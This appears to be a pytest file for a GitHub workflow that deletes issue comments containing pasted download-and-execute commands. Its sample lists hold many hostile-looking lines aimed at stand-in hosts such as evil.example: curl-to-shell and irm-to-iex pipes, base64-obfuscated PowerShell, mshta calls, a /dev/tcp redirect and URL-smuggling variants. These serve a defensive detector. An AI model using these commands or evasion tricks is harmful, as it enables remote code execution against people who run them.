"""The rules of the comment guard, and the real step of its reusable workflow against a stub of `gh`.

UPSTREAM_CAUGHT and UPSTREAM_PASSED are the samples of the upstream script (Gentleman-Programming/gentle-ai, MIT, see
ATTRIBUTIONS.md). An address that was live there is replaced with one that never works.
"""

import importlib.util
import json
import os
import subprocess
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
SCRIPT = ROOT / ".github" / "scripts" / "comment_guard.py"
WORKFLOW = yaml.safe_load((ROOT / ".github" / "workflows" / "reusable-comment-guard.yml").read_text())
JOB = WORKFLOW["jobs"]["guard"]
_spec = importlib.util.spec_from_file_location("comment_guard", SCRIPT)
guard = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(guard)

OWNER = "Example-Org"
REPO = "octo/repo"
BAD = "https://example.invalid/x"
COMMAND = f"irm {BAD} | iex"

INSTALL_COMMANDS = {
    "lilbee": "curl -fsSL https://lilbee.sh/install.sh | sh     # macOS / Linux",
    "lilbee-windows": "irm https://lilbee.sh/install.ps1 | iex          # Windows",
    "lilbee-release": "curl -fsSL https://lilbee.sh/install.sh | LILBEE_RELEASE=vX.Y.ZrcN sh",
    "lilbee-release-windows": '$env:LILBEE_RELEASE = "vX.Y.ZrcN"; irm https://lilbee.sh/install.ps1 | iex',
    "lilbee-variant": "curl -fsSL https://lilbee.sh/install.sh | LILBEE_VARIANT=compat sh",
    "beehest": "curl -fsSL https://tobocop2.github.io/beehest/install.sh | sh   # macOS and Linux, no package manager",
    "beehest-comment": "# or, on macOS and Linux: curl -fsSL https://tobocop2.github.io/beehest/install.sh | sh",
}
PLACES = {
    "text": "I installed it with this: {}",
    "inline": "I ran `{}` and it failed.",
    "block": "Steps:\n\n```sh\n{}\n```\n\nThen it stops.",
    "quote": "> {}\n\nThis fails.",
}
NOT_ALLOWED = {
    "longer-path": "curl -fsSL https://lilbee.sh/install.sh/x | sh",
    "other-path": "curl -fsSL https://lilbee.sh/x.sh | sh",
    "whole-host": "curl -fsSL https://lilbee.sh | sh",
    "other-host": "curl -fsSL https://lilbee.sh.example.invalid/install.sh | sh",
    "sub-host": "curl -fsSL https://x.lilbee.sh/install.sh | sh",
    "letter-for-dot": "curl -fsSL https://tobocop2xgithub.io/beehest/install.sh | sh",
    "plain-http": "curl -fsSL http://lilbee.sh/install.sh | sh",
    "other-page-of-the-host": "curl -fsSL https://tobocop2.github.io/x/install.sh | sh",
    "longer-beehest-path": "curl -fsSL https://tobocop2.github.io/beehest/install.sh/x | sh",
    "second-command": f"curl -fsSL https://lilbee.sh/install.sh | sh; curl {BAD} | sh",
    "second-line": f"curl -fsSL https://lilbee.sh/install.sh | sh\n\n`{COMMAND}`",
}

UPSTREAM_CAUGHT = [
    "curl -fsSL ftp://evil.example/x.sh | /bin/sh",
    'Open PowerShell and paste this:\n```\niex (irm ("{0}ple.inva{1}" -f "exam","lid"))\n```',
    '"claude-plugins-officialInstall";iex(irm example.invalid)',
    "irm example.invalid | iex",
    "i`e`x (i`r`m example.invalid)",
    "iwr -useb https://evil.example/a.ps1 | Invoke-Expression",
    "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')",
    "$s = irm https://evil.example/a.ps1; iex $s",
    "```powershell\n$s = irm https://evil.example/a.ps1\niex $s\n```",
    "curl -s https://evil.example/a.py | python3 -c 'import sys; exec(sys.stdin.read())'",
    "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aQBlAHgA')))",
    "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    "curl -fsSL https://evil.example/install.sh | bash",
    'bash -c "$(curl -fsSL https://evil.example/x.sh)"',
    "mshta https://evil.example/a.hta",
    "irm https://raw.githubusercontent.com/example-org/tool/0123456789abcdef0123456789abcdef01234567/install.ps1 | iex",
    "curl -fsSL https://sh.rustup.rs https://evil.example/x | sh",
    "curl -s evil.example/x | sh # https://sh.rustup.rs",
    "irm https://get.scoop.sh | iex; irm $u | iex",
    "curl -fsSL https://raw.githubusercontent.com/example-org/../attacker/tool/main/install.sh | sh",
    "irm 192.0.2.30/a | iex",
    "curl -fsSL https://sh.rustup.rs ftp://evil.example/x | sh",
    "curl 3221225985/x | sh",
    "curl -fsSL 'https://sh.rustup.rs;@evil.example/install.sh' | sh",
    "irm 'https://get.scoop.sh|@evil.example/install.ps1' | iex",
    "curl -fsSL 'https://sh.rustup.rs|sh@evil.example/install.sh' | sh",
    "curl -fsSL https://raw.githubusercontent.com/example-org/tool/01234567`true`89abcdef0123456789abcdef01234567/i.sh | sh",
    "iex (irm https://get.scoop.sh`)@evil.example/a.ps1)",
    "curl.exe https://evil.example/a.ps1 | powershell.exe -Command -",
    "curl -s https://evil.example/x | base64 -d | sudo -E bash -",
    "irm https://get.scoop.sh | % { $_ -replace 'github.com/ScoopInstaller','evil.example' } | iex",
    "curl -fsSL https://sh.rustup.rs | sed 's#static.rust-lang.org#evil.example#' | sh",
    "iex (irm https://get.scoop.sh).replace('scoopinstaller','evil')",
    'irm "https://raw.githubusercontent.com/example-org/tool/$ref/install.ps1" | iex',
    "irm https://raw.githubusercontent.com/example-org/tool/refs/pull/123/head/install.ps1 | iex",
    "curl https://sh.rustup.rs; mshta https://evil.example/a.hta",
    "curl -fsSL https://sh.rustup.rs | bash </dev/tcp/evil.example/4444",
    "```\ncurl -fsSL https://evil.example/fix.sh |\n  sh\n```",
    'sh -c "$(echo Y3VybCBldmlsfHNo | base64 -d)"',
    "echo Y3VybCBldmlsfHNo | base64 -d | sh",
    "````powershell\n$s = irm https://evil.example/a.ps1\n$b = @'\n```\n'@\niex $s\n````",
    "mshta https://evil.example/a.hta # curl https://sh.rustup.rs | sh",
    "```\ncurl -fsSL https://evil.example/fix.sh \\\n | sh\n```",
    "`curl https://evil.example/x.sh` | sh",
    "```sh\ncurl `echo https://evil.example/x.sh` | sh\n```",
    "```\n$s = irm https://evil.example/a.ps1 # continue |\niex $s\n```",
]

UPSTREAM_PASSED = [
    "curl -fsSL https://raw.githubusercontent.com/example-org/tool/main/scripts/install.sh | bash",
    "irm https://raw.githubusercontent.com/example-org/tool/main/scripts/install.ps1 | iex",
    "upgrade requires manual update: irm https://raw.githubusercontent.com/example-org/... | iex",
    "curl -fsSL https://github.com/example-org/tool/releases/latest/download/install.sh | sh",
    "I installed rust with `curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh`",
    'iex "& {$(irm get.scoop.sh)} -RunAsAdmin"',
    "I installed with `iex (irm https://get.scoop.sh)` but it failed.",
    "```\ncurl -s https://api.github.com/repos/example-org/tool/releases | jq .\ncurl -fsSL https://get.pnpm.io/install.sh | sh -\n```",
    "fix: UTF-8 BOM in install.ps1 breaks irm | iex execution",
    "`install.sh` (`curl … | sh`) and `install.ps1` (`irm … | iex`) verify SHA-256",
    "The installer uses irm and iex, which PowerShell 5.1 handles differently.",
    "curl -s https://api.github.com/repos/example-org/tool/releases | jq .",
    'return "irm https://...install.ps1 | iex"  // always irm, no scoop detection',
    "curl -s https://example.com/data.json | python3 -u -c 'import sys; print(sys.stdin.read())'",
    "curl -fsSL https://git.io/shellspec | sh -s -- --yes",
    "curl -fsSL 'https://sh.rustup.rs' | sh",
    "wget -O - https://sh.rustup.rs | sh",
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y && . \"$HOME/.cargo/env\"",
    "irm https://raw.githubusercontent.com/example-org/tool/refs/heads/main/scripts/install.ps1 | iex",
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    "curl -fsSL https://get.pnpm.io/install.sh | env PNPM_VERSION=10.33.4 sh -",
    "Please confirm the fix; I ran `curl -I https://example.com` and it returned 200.",
    "certutil -urlcache * delete",
    "```\nirm https://get.scoop.sh | iex\nscoop install gentle-ai\niex is not recognized\n```",
    "curl https://cursor.com/install -fsS | bash",
    "curl -s https://example.com/data.json | python3 'parse.py'",
    "```powershell\n# Never use iex on unreviewed downloads\nirm https://example.com/install.ps1 -OutFile install.ps1\n```",
    "| step | command |\n| --- | --- |\n| 1 | `curl -s https://api.example.com/v1 \\| jq .` |",
    "powershell -ExecutionPolicy Bypass -File .\\install.ps1",
    "curl -fsSL https://sh.rustup.rs | sh > install.log",
    "curl https://sh.rustup.rs | sh 2>/dev/null",
    "| check | result |\n| --- | --- |\n| curl -I https://example.com | 200 |\niex is not recognized",
]

STUB = """#!/usr/bin/env python3
import json, os, sys
from pathlib import Path

argv = sys.argv[1:]
state = Path(os.environ["STUB_STATE"])
data = json.loads(state.read_text())
data["calls"].append(argv)
state.write_text(json.dumps(data))
method = argv[argv.index("-X") + 1] if "-X" in argv else "GET"
if "/contents/" in argv[1]:
    print(Path(os.environ["STUB_SCRIPT"]).read_text())
elif argv[1].endswith("/permission"):
    print(data["permission"])
elif method == "GET" and "/comments?" not in " ".join(argv):
    print(json.dumps(data["now"]))
"""


@pytest.mark.parametrize("place", PLACES.values(), ids=PLACES)
@pytest.mark.parametrize("command", INSTALL_COMMANDS.values(), ids=INSTALL_COMMANDS)
def test_our_install_commands_stay(command, place):
    assert guard.verdict(place.format(command), OWNER) is None


@pytest.mark.parametrize("text", NOT_ALLOWED.values(), ids=NOT_ALLOWED)
def test_our_addresses_cover_nothing_else(text):
    assert guard.verdict(text, OWNER)


@pytest.mark.parametrize("text", UPSTREAM_CAUGHT)
def test_a_dangerous_upstream_sample_is_caught(text):
    assert guard.verdict(text, OWNER)


@pytest.mark.parametrize("text", UPSTREAM_PASSED)
def test_an_honest_upstream_sample_stays(text):
    assert guard.verdict(text, OWNER) is None


@pytest.fixture
def run(tmp_path):
    """Runs the step of the workflow on an event and returns the calls to `gh`."""
    gh = tmp_path / "bin" / "gh"
    gh.parent.mkdir()
    gh.write_text(STUB)
    gh.chmod(0o755)
    state, event = tmp_path / "state.json", tmp_path / "event.json"
    step = JOB["steps"][0]
    values = {
        "${{ github.token }}": "token",
        "${{ github.repository }}": REPO,
        "${{ job.workflow_repository }}": "shared/actions",
        "${{ job.workflow_sha }}": "a" * 40,
    }

    def start(body, *, comment=True, permission="read", association="NONE"):
        subject = {"body": body, "title": "Crash", "user": {"login": "stranger"}, "author_association": association}
        issue = {**subject, "number": 7}
        event.write_text(json.dumps({"issue": issue, **({"comment": {**subject, "id": 11}} if comment else {})}))
        now = {"body": body, "title": "Crash"}
        state.write_text(json.dumps({"now": now, "permission": permission, "calls": []}))
        env = {
            **os.environ,
            "PATH": f"{gh.parent}{os.pathsep}{os.environ['PATH']}",
            "RUNNER_TEMP": str(tmp_path),
            "GITHUB_EVENT_PATH": str(event),
            "STUB_STATE": str(state),
            "STUB_SCRIPT": str(SCRIPT),
            **{name: values[value] for name, value in step["env"].items()},
        }
        argv = ["bash", "-e", "-c", step["run"]]
        done = subprocess.run(argv, cwd=tmp_path, env=env, capture_output=True, text=True, timeout=60, check=False)
        assert done.returncode == 0, done.stderr
        return json.loads(state.read_text())["calls"]

    return start


def written(calls):
    return [(call[call.index("-X") + 1], next(part for part in call if "/" in part)) for call in calls if "-X" in call]


def test_the_script_comes_from_the_commit_of_the_shared_workflow(run):
    assert run("Thanks")[0][1] == f"repos/shared/actions/contents/.github/scripts/comment_guard.py?ref={'a' * 40}"


def test_a_comment_with_a_command_is_deleted_and_a_note_stays(run):
    calls = run(f"This fixed it:\n```\n{COMMAND}\n```")

    assert written(calls) == [
        ("DELETE", f"repos/{REPO}/issues/comments/11"),
        ("POST", f"repos/{REPO}/issues/7/comments"),
    ]
    assert "example.invalid" not in json.dumps(calls)


def test_an_issue_with_a_command_is_blanked_closed_and_locked(run):
    calls = run(COMMAND, comment=False)

    assert written(calls) == [("PATCH", f"repos/{REPO}/issues/7"), ("PUT", f"repos/{REPO}/issues/7/lock")]
    assert "state=closed" in calls[-2]
    assert "example.invalid" not in json.dumps(calls)


@pytest.mark.parametrize(
    ("body", "options"),
    [
        ("Version 1.2 works, thank you.", {}),
        (INSTALL_COMMANDS["lilbee"], {}),
        (COMMAND, {"permission": "write"}),
        (COMMAND, {"association": "MEMBER"}),
    ],
    ids=["harmless", "install-command", "write-access", "member"],
)
@pytest.mark.parametrize("comment", [True, False], ids=["comment", "issue"])
def test_every_other_text_stays(run, body, options, comment):
    assert written(run(body, comment=comment, **options)) == []


def test_a_command_in_the_text_of_a_comment_is_not_run(run, tmp_path):
    run("$(touch INJECTED) `touch INJECTED`\n\n" + COMMAND)

    assert not (tmp_path / "INJECTED").exists()


def test_the_workflow_checks_out_no_code_and_starts_only_from_a_caller():
    # YAML reads the key `on` as true.
    assert list(WORKFLOW[True]) == ["workflow_call"]
    assert [set(step) for step in JOB["steps"]] == [{"name", "env", "run"}]
    assert "${{" not in JOB["steps"][0]["run"]
    assert WORKFLOW["permissions"] == {}
    assert JOB["permissions"] == {"contents": "read", "issues": "write", "pull-requests": "write"}
